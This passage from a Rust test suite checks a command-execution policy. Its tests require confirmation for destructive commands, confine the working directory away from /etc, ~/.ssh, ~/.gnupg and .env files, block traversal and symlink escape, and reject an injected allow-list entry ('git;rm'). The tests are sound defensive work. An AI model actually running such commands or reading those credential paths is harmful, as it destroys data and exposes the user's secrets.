            &["cargo", "yank", "x"],
            &["journalctl", "--vacuum-time=1d"],
        ];
        for c in destructive {
            match p.check_argv(&args(c), false) {
                Decision::Confirm(_) => {}
                other => panic!("{c:?} should need confirm, got {other:?}"),
            }
            assert_eq!(p.check_argv(&args(c), true), Decision::Allow, "{c:?} with confirm");
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn benign_verbs_do_not_need_confirm() {
        let home = temp_home("benign");
        let p = policy_with_home(&home, &["git", "docker", "systemctl", "gh", "cargo"]);
        for c in [
            vec!["git", "push", "origin", "main"],
            vec!["git", "status"],
            vec!["git", "reset", "HEAD~1"],
            vec!["docker", "ps"],
            vec!["docker", "compose", "up", "-d"],
            vec!["systemctl", "--user", "status", "hermes"],
            vec!["gh", "pr", "list"],
            vec!["cargo", "test"],
        ] {
            assert_eq!(p.check_argv(&args(&c), false), Decision::Allow, "{c:?}");
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn jail_allows_projects_and_hermes() {
        let home = temp_home("jail");
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        let got = p
            .resolve_cwd(Some(home.join("projects/repo").to_str().unwrap()))
            .unwrap();
        assert_eq!(got, home.join("projects/repo"));
        let got = p
            .resolve_cwd(Some(home.join(".hermes/profiles").to_str().unwrap()))
            .unwrap();
        assert_eq!(got, home.join(".hermes/profiles"));
        // Default cwd is ~/projects.
        assert_eq!(p.resolve_cwd(None).unwrap(), home.join("projects"));
        // Relative resolves under ~/projects.
        assert_eq!(p.resolve_cwd(Some("repo")).unwrap(), home.join("projects/repo"));
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn jail_refuses_outside_roots_and_traversal() {
        let home = temp_home("jailout");
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        fs::create_dir_all(home.join("other")).unwrap();
        for bad in [
            home.join("other").to_string_lossy().into_owned(),
            "/etc".to_string(),
            home.join("projects/../other").to_string_lossy().into_owned(),
            home.join(".ssh").to_string_lossy().into_owned(),
            home.join(".gnupg").to_string_lossy().into_owned(),
            home.join("projects/.env").to_string_lossy().into_owned(),
            "nonexistent".to_string(),
        ] {
            assert!(p.resolve_cwd(Some(&bad)).is_err(), "{bad} should be refused");
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    #[cfg(unix)] // std::os::unix::fs::symlink exists on unix only
    fn jail_refuses_symlink_escape() {
        let home = temp_home("symlink");
        fs::create_dir_all(home.join("other")).unwrap();
        std::os::unix::fs::symlink(home.join("other"), home.join("projects/link")).unwrap();
        let p = policy_with_home(&home, DEFAULT_ALLOW);
        assert!(p
            .resolve_cwd(Some(home.join("projects/link").to_str().unwrap()))
            .is_err());
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn allow_parser_validates_names() {
        let set = parse_allow("# c\ngit\n  docker  \n").unwrap();
        assert!(set.contains("git") && set.contains("docker"));
        assert!(parse_allow("/usr/bin/git\n").is_err());
        assert!(parse_allow("git;rm\n").is_err());
        assert!(parse_allow("").unwrap().is_empty());
    }

    #[test]
    fn load_missing_allow_file_uses_defaults() {
        let home = temp_home("load");
        let p = Policy::load(&home.join("missing.allow"), &home).unwrap();
        assert!(p.allow.contains("git"));
        assert!(p.allow.contains("hermes"));
        let _ = fs::remove_dir_all(&home);
    }
}
